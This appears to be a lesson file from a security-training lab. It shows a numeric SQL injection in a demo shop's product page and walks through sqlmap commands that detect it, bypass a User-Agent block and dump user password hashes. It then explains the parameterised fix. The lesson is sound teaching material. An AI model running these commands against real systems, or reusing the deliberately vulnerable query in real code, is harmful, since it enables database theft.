---
id: sqli-sqlmap
category: A03
vulnerability: SQL injection
title: The same flaw, found by a tool in a minute
target: shop
entry: products
modes: vulnerable, naive, fixed
order: 70
cwe: CWE-89
severity: 4
severity_reason: A tool dumps the whole database in a minute
guide-1-why: The category number is pasted into the query unquoted. sqlmap sends boolean, error and UNION payloads (`--technique=BEU`) through `category`, one query each, and reports the injection it found and the MySQL banner.
guide-2-why: `--tables` makes sqlmap read `information_schema` through the same injection and list the tables of `nordvik`, as the UNION lesson did by hand.
guide-3-why: `--dump` reads the chosen columns of `users`, row by row, through the injection: every username, email and password hash.
guide-4-why: The naive fix refuses any request whose `User-Agent` says sqlmap. A 403 to every request, so the tool finds no injection point.
guide-5-why: `--random-agent` sends a browser's `User-Agent`. The query is still built from the input, so the injection is back.
guide-6-why: Fixed accepts only one to three digits and sends the number as a bound parameter, so no payload changes the query: nothing is injectable.
guide-1-highlight: back-end DBMS: MySQL
guide-3-highlight: fa19d0b2cf866d5eb316667e61745a6e
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
source: shop/src/variants/sqli-sqlmap
summary-vulnerability: The Products page pastes `category` from the URL into its SQL as a bare number: no quote to break out of, but built from input all the same.
summary-exploit: sqlmap finds the injection in `products?category=2` by itself, names MySQL and its version, lists the tables and dumps every user's password hash.
summary-fix: Fixed accepts only a number of at most three digits and binds it as a `?` parameter. Blocking the tool's `User-Agent` was never a fix.
---

## What

The Nordvik shop has a **Products** page with one tab per category. Clicking **Textiles** loads
`products?category=2`, and the shop pastes that `2` straight into its SQL. It is a bare number, so
there is no quote to break out of, but the query is built from the URL all the same.

You have already walked this kind of hole by hand: error messages, UNION, one bit at a time. An
attacker does not have to. **sqlmap** is a free tool that takes a URL, works out by itself which
parameter is injectable and how, and then reads the database. This lesson runs it from the attacker
box and shows what a "fix" aimed at the tool does, and does not do.

## Demo

**1. Vulnerable.** The Victim pane shows the shop's category page. Click **Textiles**: four products,
and the address is now `products?category=2`. That URL is everything sqlmap needs. Run it from the
attacker box:

```attacker-terminal
sqlmap -u 'http://shop:3000/v/sqli-sqlmap/vulnerable/products?category=2' --batch --flush-session --technique=BEU --banner
```

`--batch` answers sqlmap's questions with the defaults, `--flush-session` forgets earlier runs and
`--technique=BEU` limits it to boolean, error and UNION payloads (the slow time-based tests would
add minutes and find nothing new here). Watch the trace strip while it runs: every query sqlmap's
payloads produced, one line each, as fast as the tool sends them. Then it reports
`Parameter: category (GET)`, the injection types it found, `back-end DBMS: MySQL` and the exact
version as the banner. Now what does the database hold?

```attacker-terminal
sqlmap -u 'http://shop:3000/v/sqli-sqlmap/vulnerable/products?category=2' --batch --technique=BEU -D nordvik --tables
```

sqlmap remembers what it found, so this goes straight to work: it reads `information_schema`,
the same catalogue the UNION lesson queried by hand, and prints `categories`, `orders`,
`products` and `users`. And the users:

```attacker-terminal
sqlmap -u 'http://shop:3000/v/sqli-sqlmap/vulnerable/products?category=2' --batch --technique=BEU -D nordvik -T users -C username,email,password_hash --dump --disable-hashing
```

The rows come back as a table, `admin` with `fa19d0b2cf866d5eb316667e61745a6e` among them.
(`--disable-hashing` stops sqlmap offering to crack the hashes: the A02 lessons do that.)

**2. Naive fix.** Switch to *Naive fix* (press `2`). The shop now refuses requests whose
`User-Agent` says `sqlmap`. Run the same command against it:

```attacker-terminal
sqlmap -u 'http://shop:3000/v/sqli-sqlmap/naive/products?category=2' --batch --flush-session --technique=BEU --banner
```

`403 (Forbidden)`, and no injection point: the tool gives up. Now let it present itself as a
browser instead:

```attacker-terminal
sqlmap -u 'http://shop:3000/v/sqli-sqlmap/naive/products?category=2' --batch --flush-session --technique=BEU --banner --random-agent
```

The injection and the banner are back. The block stopped the tool's name, not the attack.

**3. Fixed.** Switch to *Fixed* (press `3`), where Textiles still lists the same four products,
and run sqlmap against it:

```attacker-terminal
sqlmap -u 'http://shop:3000/v/sqli-sqlmap/fixed/products?category=2' --batch --flush-session --technique=BEU
```

It tries its payloads and ends with `all tested parameters do not appear to be injectable`.

## Why

The vulnerable code, in `vulnerable.ts`:

```ts
const sql = `SELECT name, price_sek, description FROM products WHERE category_id = ${category} ORDER BY name`;
```

- `category` is the raw URL value. For `2` the database receives `… WHERE category_id = 2 ORDER BY name`;
  for `2 AND 1=1` it receives a different question, for `2 AND 1=2` yet another. That is all
  sqlmap needs to see: the page changes when the SQL changes.
- A number in SQL has no quotes, so there is nothing for the attacker to close. Escaping quotes
  would not have helped here, which is one more reason escaping is not the answer.
- sqlmap tried boolean payloads (`AND 1=1` against `AND 1=2`) and UNION payloads (it found that the
  query has three columns, as you did with `ORDER BY`), then read `information_schema` and the `users`
  table through the UNION. Nothing it did is new: it is the earlier lessons, automated.
- It tried error payloads too (a query that makes MySQL print part of the answer), and they failed: the
  page prints no database error, only "Something went wrong". That sentence is still a hint. A broken
  query looks different from a working one, and a tool needs nothing more than a page that differs.

## Fix

The change, in `fixed.ts`:

```ts
if (!/^\d{1,3}$/.test(category)) {
  // …a trace note, then:
  return "invalid";
}
const SQL = "SELECT name, price_sek, description FROM products WHERE category_id = ? ORDER BY name";
const [rows] = await db.execute(SQL, [Number(category)]);
```

- **Validate the type.** A category is a small whole number. Anything else gets a `400`
  "Unknown category." and never reaches the database.
- **Bind the value.** `db.execute` sends the query and the number separately, so even a number-shaped
  string can only be a value.

**Why the naive fix failed.** The `User-Agent` header is the client's to choose:

- `--random-agent` (or `curl -A`) replaces it with a browser's. The check looked at who was asking, not
  at what was being asked;
- the query is still built from the URL, so the hole is exactly where it was. A person with a browser, a
  proxy or one line of `curl` gets through with no tool at all;
- blocking tools by name, address or speed is useful against noise. It is never a fix for a flaw.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Tools like sqlmap find an injectable parameter from a URL and read the database in minutes: assume
  every injectable parameter is found.
- Never build SQL by concatenation, numbers included. Validate the type and bind the value.
- Don't defend against a tool by its name or `User-Agent`: the attacker chooses both.
- Weakness: [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html).
- Further reading: the [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).
